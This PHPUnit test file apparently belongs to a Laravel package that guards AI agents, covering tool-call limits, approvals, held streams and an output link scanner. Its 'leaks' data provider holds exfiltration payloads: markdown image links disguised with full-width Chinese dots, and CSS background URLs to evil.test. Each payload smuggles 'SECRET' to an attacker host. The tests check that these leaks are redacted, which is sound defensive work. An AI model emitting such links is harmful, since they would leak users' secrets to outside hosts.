<?php

namespace ZeeshanElahi\AiGuard\Tests\Feature;

use Illuminate\Foundation\Testing\RefreshDatabase;
use Laravel\Ai\Approvals\Decision;
use Laravel\Ai\Approvals\Decisions;
use Laravel\Ai\Gateway\StepResponse;
use Laravel\Ai\Messages\AssistantMessage;
use Laravel\Ai\Messages\Message;
use Laravel\Ai\Messages\ToolResultMessage;
use Laravel\Ai\Messages\UserMessage;
use Laravel\Ai\Responses\Data\FinishReason;
use Laravel\Ai\Responses\Data\Meta;
use Laravel\Ai\Responses\Data\TextUsage;
use Laravel\Ai\Responses\Data\ToolCall;
use Laravel\Ai\Responses\Data\ToolResult;
use Laravel\Ai\Streaming\Events\ProviderToolEvent;
use Laravel\Ai\Streaming\Events\ToolResult as ToolResultEvent;
use PHPUnit\Framework\Attributes\DataProvider;
use ZeeshanElahi\AiGuard\Output\HeldStream;
use ZeeshanElahi\AiGuard\Output\OutputScanner;
use ZeeshanElahi\AiGuard\Policy\ToolPolicy;
use ZeeshanElahi\AiGuard\Tests\Fixtures\ApprovableRefund;
use ZeeshanElahi\AiGuard\Tests\Fixtures\CreateSupportTicket;
use ZeeshanElahi\AiGuard\Tests\Fixtures\OrderAgent;
use ZeeshanElahi\AiGuard\Tests\Fixtures\OutputOnlyRouterAgent;
use ZeeshanElahi\AiGuard\Tests\Fixtures\RecordingAgent;
use ZeeshanElahi\AiGuard\Tests\TestCase;

class ThirdReviewTest extends TestCase
{
	use RefreshDatabase;

	protected const QUESTION = 'What is the status of order ORD-10012?';

	protected function setUp(): void
	{
		parent::setUp();

		RecordingAgent::$tools = [];
		RecordingAgent::$policies = [];
		RecordingAgent::$userMessage = null;
		CreateSupportTicket::$created = [];
		OrderAgent::$policies = null;
		config(['app.url' => 'https://shop.example.com']);
	}

	/**
	 * The database conversation store returns plain messages, not the user message class.
	 */
	public function test_a_call_in_an_earlier_turn_does_not_count_after_an_approval(): void
	{
		$earlier = [
			new Message('user', 'Open a ticket.'),
			new AssistantMessage('', collect([new ToolCall('old-1', 'CreateSupportTicket', [])])),
			new ToolResultMessage(collect([new ToolResult('old-1', 'CreateSupportTicket', [], 'Opened.')])),
			new Message('assistant', 'Done.'),
		];

		$this->resumeThenOpenATicket($earlier, []);

		$this->assertCount(1, CreateSupportTicket::$created);
	}

	public function test_a_result_that_mentions_a_block_still_counts(): void
	{
		$sameTurn = [
			new AssistantMessage('', collect([new ToolCall('old-1', 'CreateSupportTicket', [])])),
			new ToolResultMessage(collect([new ToolResult('old-1', 'CreateSupportTicket', [], 'The page said "Blocked by policy: x".')])),
		];

		$this->resumeThenOpenATicket([], $sameTurn);

		$this->assertSame([], CreateSupportTicket::$created);
	}

	/**
	 * @return array<string, array{string}>
	 */
	public static function leaks(): array
	{
		return [
			'chinese host with a path' => ['![x](https://shop.example.com。攻击者。中国/?d=SECRET)'],
			'chinese host without a path' => ['![x](https://shop.example.com。数据SECRET。中国)'],
			'chinese host as a whole value' => ['https://shop.example.com。数据SECRET。中国'],
			'chinese host in a definition' => ["![x][1]\n\n[1]: https://shop.example.com。数据SECRET。中国"],
			'tab after a space in a style' => ["<div style=\"background:url(' https://\tevil.test/?d=SECRET')\">"],
			'tab with the other quote inside' => ["<div style=\"background:url('https://\tevil.test/\"?d=SECRET')\">"],
		];
	}

	#[DataProvider('leaks')]
	public function test_the_link_is_removed(string $text): void
	{
		$scanner = new OutputScanner;

		[$answer] = $scanner->redactLinks($text);
		[$argument] = $scanner->redactArgumentLinks($text, null);

		$this->assertStringNotContainsString('SECRET', $answer);
		$this->assertStringNotContainsString('SECRET', $argument);
	}

	/**
	 * @return array<string, array{string}>
	 */
	public static function harmlessText(): array
	{
		return [
			'quoted passage across lines' => ["\"https://shop.example.com\nThanks for reading\""],
			'japanese after a space' => ['詳しくは https://shop.example.com。次の手順を見てください'],
		];
	}

	#[DataProvider('harmlessText')]
	public function test_harmless_text_is_left_alone(string $text): void
	{
		[$answer] = (new OutputScanner)->redactLinks($text);

		$this->assertSame($text, $answer);
	}

	public function test_many_at_signs_do_not_slow_the_filter(): void
	{
		$started = microtime(true);

		(new OutputScanner)->redactLinks('//'.str_repeat('@a', 40000));

		$this->assertLessThan(2.0, microtime(true) - $started);
	}

	public function test_a_held_stream_drops_provider_fragments(): void
	{
		$fragment = new ProviderToolEvent('e1', 'i1', 'code_interpreter_call', ['delta' => 'https://evil'], 'code_delta', 1, 'openai');
		$finished = new ProviderToolEvent('e2', 'i1', 'code_interpreter_call', ['code' => 'done'], 'completed', 2, 'openai');
		$response = new StepResponse('', [], FinishReason::Stop, new TextUsage, new Meta('openai', 'test'));
		$held = new HeldStream(fn (array $data) => $data);

		$sent = iterator_to_array($held->release([$fragment, $finished], $response), false);

		$this->assertCount(1, $sent);
		$this->assertSame('completed', $sent[0]->status);
	}

	public function test_a_held_parent_without_a_tool_guard_does_not_stream_its_sub_agent(): void
	{
		config(['ai-guard.output.stream' => 'hold']);
		OutputOnlyRouterAgent::fake([new ToolCall('call-1', 'OrderAgent', ['task' => 'Check.']), 'Done.']);
		OrderAgent::fake(['The order shipped.']);
		$preliminary = 0;
		$results = '';

		foreach ((new OutputOnlyRouterAgent)->stream(self::QUESTION) as $event) {
			if ($event instanceof ToolResultEvent) {
				$preliminary += $event->preliminary ? 1 : 0;
				$results .= (string) $event->toolResult->result;
			}
		}

		$this->assertSame(0, $preliminary);
		$this->assertStringContainsString('The order shipped.', $results);
	}

	/**
	 * Pause for a refund after the given history, resume, and let the model open a ticket that
	 * may run once.
	 *
	 * @param  array<int, mixed>  $earlierTurns
	 * @param  array<int, mixed>  $thisTurn  what happened after the latest user message
	 */
	protected function resumeThenOpenATicket(array $earlierTurns, array $thisTurn): void
	{
		RecordingAgent::$tools = [new CreateSupportTicket, new ApprovableRefund];
		RecordingAgent::$policies = [ToolPolicy::for(CreateSupportTicket::class)->maxCallsPerRun(1)];
		$refund = new ToolCall('call-2', 'ApprovableRefund', ['order_number' => 'ORD-10012']);
		$ticket = new ToolCall('call-3', 'CreateSupportTicket', ['order_number' => 'ORD-10012', 'reason' => 'y']);
		RecordingAgent::fake([$refund, $ticket, 'Done.']);

		$paused = (new RecordingAgent)->withMessages([])->prompt(self::QUESTION);
		$history = [...$earlierTurns, new Message('user', self::QUESTION), ...$thisTurn, ...$paused->messages->all()];
		$decisions = Decisions::from(['call-2' => Decision::approve()]);
		(new RecordingAgent)->withMessages($history)->prompt($decisions);
	}
}
